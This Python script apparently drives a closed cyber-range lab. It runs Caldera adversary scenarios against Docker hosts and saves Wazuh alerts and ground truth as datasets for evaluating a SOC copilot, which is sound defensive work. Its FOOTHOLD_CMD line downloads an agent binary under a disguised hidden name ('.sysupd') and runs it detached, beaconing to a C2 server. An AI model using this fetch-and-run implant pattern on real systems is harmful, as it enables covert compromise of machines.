"""Run one attack scenario on the range and save it as a self-contained dataset.

    ~/venv/bin/python lab/run_scenario.py --scenario s2-data-theft-ftp --seed 7
    ~/venv/bin/python lab/run_scenario.py --scenario all --repeat 3      # batch

What one run does (R2.3-R2.5, R1.3):
  1. re-creates the four range hosts from their images (clean state) with the
     run's benign-noise level, and waits until their Wazuh agents are active;
  2. lets benign activity run for a warm-up period;
  3. places the first Caldera agent on web-01 (assumed breach: initial access is
     out of scope) and starts the scenario's adversary profile (stock abilities);
  4. waits for the operation to finish plus a settle time for late alerts;
  5. saves runs/<run_id>/: meta.json, ground_truth.jsonl (every executed step:
     time, host, ATT&CK id, outcome), alerts.raw.jsonl (Wazuh alerts of the run
     window), alerts.jsonl (normalized), benign.jsonl (benign ground truth).
Variation between runs (R2.4) comes from the seed: noise level, agent beacon
interval, jitter and warm-up time.

Only Caldera's REST API and `docker` are used. Everything stays inside the range.
"""

from __future__ import annotations

import argparse
import base64
import json
import random
import re
import subprocess
import sys
import threading
import time
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path

LAB = Path(__file__).resolve().parent
REPO = LAB.parent
sys.path.insert(0, str(REPO / "src"))

from soc_copilot.models import BenignAction, GroundTruthStep, RunMeta  # noqa: E402

CALDERA = "http://127.0.0.1:8888/api/v2"
FACTS_DB = "5f1c2e7a-4b1d-4c8e-9f00-50c0c0110001"  # lab/caldera/sources/range-facts.yml (-> db-01)
FACTS_WS = "5f1c2e7a-4b1d-4c8e-9f00-50c0c0110002"  # lab/caldera/sources/range-facts-ws.yml (-> ws-01)
ATOMIC_PLANNER = "aaa7c857-37a0-4c4a-85f7-4e9f7f30e31a"
#: scenario -> (Caldera adversary profile, fact source)
SCENARIOS = {
    "s1-recon-lateral": ("0c5a1e01-50c0-4c01-9000-000000000001", FACTS_DB),
    "s2-data-theft-ftp": ("0c5a1e01-50c0-4c01-9000-000000000002", FACTS_DB),
    "s3-c2-exfil-persist": ("0c5a1e01-50c0-4c01-9000-000000000003", FACTS_DB),
    "s4-ws-pivot-impact": ("0c5a1e01-50c0-4c01-9000-000000000004", FACTS_WS),
    "s5-ws-credential-hunt": ("0c5a1e01-50c0-4c01-9000-000000000005", FACTS_WS),
}
HOSTS = {"web-01": "10.10.0.11", "db-01": "10.10.0.12", "ws-01": "10.10.0.13", "sink-01": "10.10.0.99"}
IP_TO_HOST = {ip: h for h, ip in HOSTS.items()}
CONTAINER = "soc-lab-{}-1"
FOOTHOLD_CMD = (
    'cd /tmp && curl -s -X POST -H "file:sandcat.go" -H "platform:linux" '
    "http://caldera:8888/file/download -o .sysupd && chmod +x .sysupd && "
    "(setsid nohup ./.sysupd -server http://caldera:8888 -group red >/dev/null 2>&1 &)"
)
STATUS = {0: "success", 1: "failed", 124: "timeout"}


def log(msg: str) -> None:
    print(f"[{datetime.now(timezone.utc):%H:%M:%S}] {msg}", flush=True)


def env() -> dict[str, str]:
    out = {}
    for line in (LAB / "secrets" / "lab.env").read_text().splitlines():
        if "=" in line and not line.startswith("#"):
            k, v = line.split("=", 1)
            out[k] = v
    return out


SECRETS = env()


def api(method: str, path: str, body: dict | None = None):
    req = urllib.request.Request(
        CALDERA + path,
        method=method,
        data=json.dumps(body).encode() if body is not None else None,
        headers={"KEY": SECRETS["CALDERA_API_KEY_RED"], "Content-Type": "application/json"},
    )
    with urllib.request.urlopen(req, timeout=30) as r:
        raw = r.read()
    return json.loads(raw) if raw else None


def sh(*args: str, check: bool = True, capture: bool = True) -> str:
    res = subprocess.run(list(args), capture_output=capture, text=True)
    if check and res.returncode != 0:
        raise RuntimeError(f"{' '.join(args)} failed: {res.stderr.strip()}")
    return res.stdout if capture else ""


def compose(*args: str, noise: int | None = None) -> str:
    cmd = ["docker", "compose", "--env-file", str(LAB / "secrets" / "lab.env"), "-f", str(LAB / "docker-compose.yml")]
    full_env = None
    if noise is not None:
        import os

        full_env = dict(os.environ, BENIGN_NOISE=str(noise))
    res = subprocess.run(cmd + list(args), capture_output=True, text=True, env=full_env)
    if res.returncode != 0:
        raise RuntimeError(f"compose {' '.join(args)} failed: {res.stderr.strip()}")
    return res.stdout


def parse_ts(value: str) -> datetime:
    """Caldera '2026-11-22T13:35:10Z' / Wazuh '2026-11-22T13:35:10.123+0000' -> aware UTC."""
    value = value.replace("Z", "+00:00")
    value = re.sub(r"([+-]\d\d)(\d\d)$", r"\1:\2", value)
    return datetime.fromisoformat(value).astimezone(timezone.utc)


# ----------------------------------------------------------------------- steps


def manager_agents() -> dict[str, tuple[str, str]]:
    """Range host -> (Wazuh agent id, status), from the manager's agent list."""
    out = compose("exec", "-T", "wazuh-manager", "/var/ossec/bin/agent_control", "-l")
    return {m.group(2): (m.group(1), m.group(3))
            for m in re.finditer(r"ID: (\d+), Name: ([\w-]+), IP: \S+, (\w+)", out) if m.group(2) in HOSTS}


def started_since(t: datetime) -> set[str]:
    """Hosts whose new agent has sent its 'agent started' event (rule 503) after t."""
    tail = compose("exec", "-T", "wazuh-manager", "tail", "-n", "3000", "/var/ossec/logs/alerts/alerts.json")
    hosts = set()
    for line in tail.splitlines():
        try:
            a = json.loads(line)
            if a["rule"]["id"] == "503" and parse_ts(a["timestamp"]) >= t:
                hosts.add(a["agent"]["name"])
        except (ValueError, KeyError):
            continue
    return hosts


def reset_range(noise: int) -> None:
    """Re-create the range hosts from their images and wait until every NEW Wazuh
    agent is connected. The old agent entries are removed first: otherwise the
    manager keeps them 'Active' for a while, refuses the new enrollments, and the
    new agents buffer their events and send them minutes later with wrong alert
    timestamps (problem P3)."""
    log(f"re-creating range hosts (noise={noise})")
    old = manager_agents()
    for host, (agent_id, _) in old.items():
        compose("exec", "-T", "wazuh-manager", "/var/ossec/bin/manage_agents", "-r", agent_id)
    t_reset = datetime.now(timezone.utc)
    compose("up", "-d", "--force-recreate", "web-01", "db-01", "ws-01", "sink-01", noise=noise)
    for _ in range(90):
        cur = manager_agents()
        fresh = {h for h, (aid, st) in cur.items() if st == "Active" and aid != old.get(h, ("",))[0]}
        if fresh == set(HOSTS) and started_since(t_reset) >= set(HOSTS):
            log("all 4 new agents connected")
            return
        time.sleep(4)
    raise RuntimeError("Wazuh agents did not reconnect after the reset")


def clear_caldera_agents() -> None:
    for agent in api("GET", "/agents") or []:
        api("DELETE", f"/agents/{agent['paw']}")


def place_foothold() -> datetime:
    t = datetime.now(timezone.utc)
    sh("docker", "exec", CONTAINER.format("web-01"), "bash", "-c", FOOTHOLD_CMD)
    for _ in range(40):
        if any(a["host"] == "web-01" for a in api("GET", "/agents") or []):
            log("foothold agent on web-01 registered")
            return t
        time.sleep(2)
    raise RuntimeError("foothold agent did not register")


def run_operation(name: str, adversary_id: str, source_id: str, jitter: str, timeout_s: int) -> dict:
    op = api("POST", "/operations", {
        "name": name, "adversary": {"adversary_id": adversary_id}, "source": {"id": source_id},
        "planner": {"id": ATOMIC_PLANNER}, "group": "red", "auto_close": True,
        "jitter": jitter, "state": "running",
    })
    log(f"operation {op['id']} started")
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        op = api("GET", f"/operations/{op['id']}")
        if op["state"] == "finished":
            log("operation finished")
            return op
        time.sleep(5)
    api("PATCH", f"/operations/{op['id']}", {"state": "finished"})
    log("operation timed out; stopped")
    return api("GET", f"/operations/{op['id']}")


def ground_truth(op: dict, foothold_ts: datetime) -> list[GroundTruthStep]:
    links = api("GET", f"/operations/{op['id']}/links") or []
    steps = [GroundTruthStep(
        step_id=f"foothold-{op['id'][:8]}", order=0, ts_start=foothold_ts,
        ts_end=foothold_ts + timedelta(seconds=5), host="web-01",
        ability_name="Initial agent placed on web-01 (assumed breach)", tactic="command-and-control",
        technique_id="T1105", technique_name="Ingress Tool Transfer", command=FOOTHOLD_CMD,
        outcome="success",
    )]
    links = [lk for lk in links if lk.get("collect") or lk.get("finish")]
    links.sort(key=lambda lk: lk.get("collect") or lk.get("decide"))
    for i, lk in enumerate(links, start=1):
        cmd = lk.get("plaintext_command") or ""
        if not cmd:
            try:
                cmd = base64.b64decode(lk.get("command", "")).decode("utf-8", "replace")
            except Exception:
                cmd = lk.get("command", "")
        targets = sorted({IP_TO_HOST[ip] for ip in re.findall(r"10\.10\.0\.\d+", cmd) if ip in IP_TO_HOST} - {lk["host"]})
        ab = lk["ability"]
        status = int(lk.get("status", -1))
        # Caldera's end-of-operation cleanup (rm staged files, kill agents) is attacker
        # activity too, but not a scenario step: tactic "cleanup" lets the evaluation
        # leave it out of the expected chain while labeling still sees it.
        cleanup = bool(lk.get("cleanup"))
        steps.append(GroundTruthStep(
            step_id=lk["id"], order=i,
            ts_start=parse_ts(lk.get("collect") or lk["decide"]),
            ts_end=parse_ts(lk["finish"]) if lk.get("finish") else None,
            host=lk["host"], target_hosts=targets, paw=lk["paw"], ability_id=ab["ability_id"],
            ability_name=ab["name"] + (" (cleanup)" if cleanup else ""),
            tactic="cleanup" if cleanup else ab["tactic"], technique_id=ab["technique_id"],
            technique_name=ab["technique_name"], command=cmd.strip(),
            outcome=STATUS.get(status, "skipped" if status < 0 else "unknown"),
            pid=int(lk["pid"]) if str(lk.get("pid", "")).isdigit() else None,
        ))
    return steps


def collect_alerts(t0: datetime, t1: datetime) -> list[dict]:
    raw = compose("exec", "-T", "wazuh-manager", "cat", "/var/ossec/logs/alerts/alerts.json")
    out = []
    for line in raw.splitlines():
        try:
            a = json.loads(line)
            ts = parse_ts(a["timestamp"])
        except (ValueError, KeyError):
            continue
        if t0 <= ts <= t1 and a.get("agent", {}).get("name") in HOSTS:
            out.append(a)
    return out


def collect_benign(t0: datetime, t1: datetime) -> list[BenignAction]:
    out = []
    for h in HOSTS:
        raw = sh("docker", "exec", CONTAINER.format(h), "cat", "/var/log/benign/actions.jsonl", check=False)
        for line in raw.splitlines():
            try:
                b = BenignAction.model_validate_json(line)
            except ValueError:
                continue
            if t0 <= b.ts <= t1:
                out.append(b)
    return sorted(out, key=lambda b: b.ts)


def stop_agents(strict: bool = False) -> str:
    """Stop every Caldera agent on the range hosts from the host side (lab/scripts/kill_agents.sh):
    no command runs inside a range host, so no alert reaches the run or a live Copilot. The old
    `docker exec ... pkill -f sandcat; pkill -f .sysupd` killed its own shell first (its command
    line contains "sandcat"), so the foothold agent survived; a --no-reset run after a demo then
    could not place its foothold (P11). ``strict``: raise if an agent survives (before a run;
    after a run a warning is enough, the run's data must still be saved)."""
    res = subprocess.run([str(LAB / "scripts" / "kill_agents.sh")], capture_output=True, text=True)
    out = res.stdout.strip()
    if res.returncode != 0:
        message = f"Caldera agents still running on the range hosts:\n{out}\n{res.stderr.strip()}"
        if strict:
            raise RuntimeError(message)
        log(f"WARNING: {message}")
    return out


class MemorySampler:
    """Peak memory of the whole lab stack during a run (measure 8, acceptance criterion
    "peak memory has been recorded"). A background thread reads `docker stats` every
    ``interval_s`` seconds and keeps, per container, the largest value seen, plus the
    largest sum over all containers at one moment (the number that must fit in 16 GB)."""

    UNITS = {"b": 1 / 2**20, "kib": 1 / 1024, "kb": 1 / 1024, "mib": 1, "mb": 1, "gib": 1024, "gb": 1024}

    def __init__(self, interval_s: float = 10.0):
        self.interval_s = interval_s
        self.peak_total = 0.0
        self.peak: dict[str, float] = {}
        self._stop = threading.Event()
        self._thread = threading.Thread(target=self._loop, daemon=True)

    @classmethod
    def _mib(cls, text: str) -> float:
        m = re.match(r"([\d.]+)\s*([A-Za-z]+)", text.strip())
        return float(m.group(1)) * cls.UNITS.get(m.group(2).lower(), 1) if m else 0.0

    def sample(self) -> None:
        out = sh("docker", "stats", "--no-stream", "--format", "{{.Name}};{{.MemUsage}}", check=False)
        total = 0.0
        for line in out.splitlines():
            name, _, usage = line.partition(";")
            if not name.startswith("soc-lab-"):
                continue
            mib = self._mib(usage.split("/")[0])
            total += mib
            self.peak[name] = max(self.peak.get(name, 0.0), mib)
        self.peak_total = max(self.peak_total, total)

    def _loop(self) -> None:
        while not self._stop.is_set():
            try:
                self.sample()
            except Exception:  # noqa: BLE001 - a missed sample must never break a run
                pass
            self._stop.wait(self.interval_s)

    def start(self) -> "MemorySampler":
        self._thread.start()
        return self

    def stop(self) -> dict:
        self._stop.set()
        self._thread.join(timeout=30)
        return {"total": round(self.peak_total, 1),
                "per_container": {k: round(v, 1) for k, v in sorted(self.peak.items())},
                "interval_s": self.interval_s}


def write_run(root: Path, meta: RunMeta, raw_alerts: list[dict], steps, benign) -> Path:
    d = root / meta.run_id
    d.mkdir(parents=True, exist_ok=False)
    (d / "meta.json").write_text(meta.model_dump_json(indent=2), encoding="utf-8")
    with open(d / "alerts.raw.jsonl", "w", encoding="utf-8") as f:
        for a in raw_alerts:
            f.write(json.dumps(a) + "\n")
    with open(d / "ground_truth.jsonl", "w", encoding="utf-8") as f:
        for s in steps:
            f.write(s.model_dump_json() + "\n")
    with open(d / "benign.jsonl", "w", encoding="utf-8") as f:
        for b in benign:
            f.write(b.model_dump_json() + "\n")
    try:  # normalized alerts, if the Copilot's ingest module is available
        from soc_copilot.ingest.wazuh import normalize_wazuh_alert

        with open(d / "alerts.jsonl", "w", encoding="utf-8") as f:
            for a in raw_alerts:
                f.write(normalize_wazuh_alert(a).model_dump_json() + "\n")
    except Exception as exc:  # noqa: BLE001 - raw alerts are the source of truth
        log(f"normalized alerts skipped: {exc}")
    return d


def git_sha() -> str:
    try:
        return sh("git", "-C", str(REPO), "rev-parse", "--short", "HEAD").strip()
    except Exception:  # noqa: BLE001
        return "unknown"


def run_one(scenario: str, seed: int, root: Path, timeout_s: int, *, reset: bool = True,
            warmup_s: int | None = None) -> Path:
    rng = random.Random(seed)
    noise = rng.choice([1, 2, 3])
    sleep_min, sleep_max = rng.choice([(2, 5), (3, 8), (5, 12)])
    jitter = rng.choice(["2/4", "3/6", "4/8"])
    warmup = rng.randint(45, 120) if warmup_s is None else warmup_s
    settle = 45
    run_id = f"{datetime.now(timezone.utc):%Y%m%dT%H%M%S}_{scenario}_s{seed}"
    log(f"=== {run_id}: noise={noise} sleep={sleep_min}-{sleep_max} jitter={jitter} warmup={warmup}s")

    if reset:
        reset_range(noise)
    else:  # demo: the range is already up (its own noise level is kept)
        log("no reset: using the running range")
        # An agent left over from an earlier demo (web-01 isolated, so Caldera's cleanup missed
        # it) would block the foothold; stopped from the host side, so no alert shows (P11).
        for line in stop_agents(strict=True).splitlines():
            log(line.strip())
    memory = MemorySampler().start()
    clear_caldera_agents()
    api("PATCH", "/config/agents", {"sleep_min": sleep_min, "sleep_max": sleep_max, "untrusted_timer": 90, "watchdog": 0})
    t0 = datetime.now(timezone.utc)
    log(f"benign warm-up {warmup}s")
    time.sleep(warmup)
    foothold_ts = place_foothold()
    adversary_id, source_id = SCENARIOS[scenario]
    op = run_operation(run_id, adversary_id, source_id, jitter, timeout_s)
    log(f"settling {settle}s for late alerts and cleanup results")
    time.sleep(settle)
    steps = ground_truth(op, foothold_ts)  # after the settle time, so cleanup links have final status
    stop_agents()
    t1 = datetime.now(timezone.utc)
    peak_memory = memory.stop()

    raw_alerts = collect_alerts(t0, t1)
    benign = collect_benign(t0, t1)
    meta = RunMeta(
        run_id=run_id, scenario=scenario, adversary_id=adversary_id, started_at=t0, ended_at=t1,
        settings={"seed": seed, "noise": noise, "agent_sleep": [sleep_min, sleep_max], "jitter": jitter,
                  "warmup_s": warmup, "settle_s": settle, "reset": reset, "operation_id": op["id"], "fact_source": source_id, "peak_memory_mb": peak_memory},
        tool_versions={"caldera": "5.3.0", "wazuh": "4.14.10", "soc_copilot": git_sha()},
        hosts=HOSTS,
    )
    d = write_run(root, meta, raw_alerts, steps, benign)
    ok = sum(s.outcome == "success" for s in steps)
    log(f"saved {d.name}: {len(steps)} steps ({ok} ok), {len(raw_alerts)} alerts, {len(benign)} benign actions")
    return d


def main() -> int:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--scenario", required=True, choices=[*SCENARIOS, "all"])
    p.add_argument("--seed", type=int, default=None)
    p.add_argument("--repeat", type=int, default=1)
    p.add_argument("--out", type=Path, default=REPO / "runs")
    p.add_argument("--timeout", type=int, default=900)
    p.add_argument("--no-reset", action="store_true",
                   help="demo: do not re-create the range hosts (leftover Caldera agents are stopped first)")
    p.add_argument("--warmup", type=int, default=None, help="benign warm-up seconds (default: random 45-120)")
    args = p.parse_args()
    scenarios = list(SCENARIOS) if args.scenario == "all" else [args.scenario]
    base = args.seed if args.seed is not None else int(time.time()) % 10000
    args.out.mkdir(parents=True, exist_ok=True)
    for r in range(args.repeat):
        for i, sc in enumerate(scenarios):
            run_one(sc, base + r * 100 + i, args.out, args.timeout, reset=not args.no_reset,
                    warmup_s=args.warmup)
    return 0


if __name__ == "__main__":
    sys.exit(main())
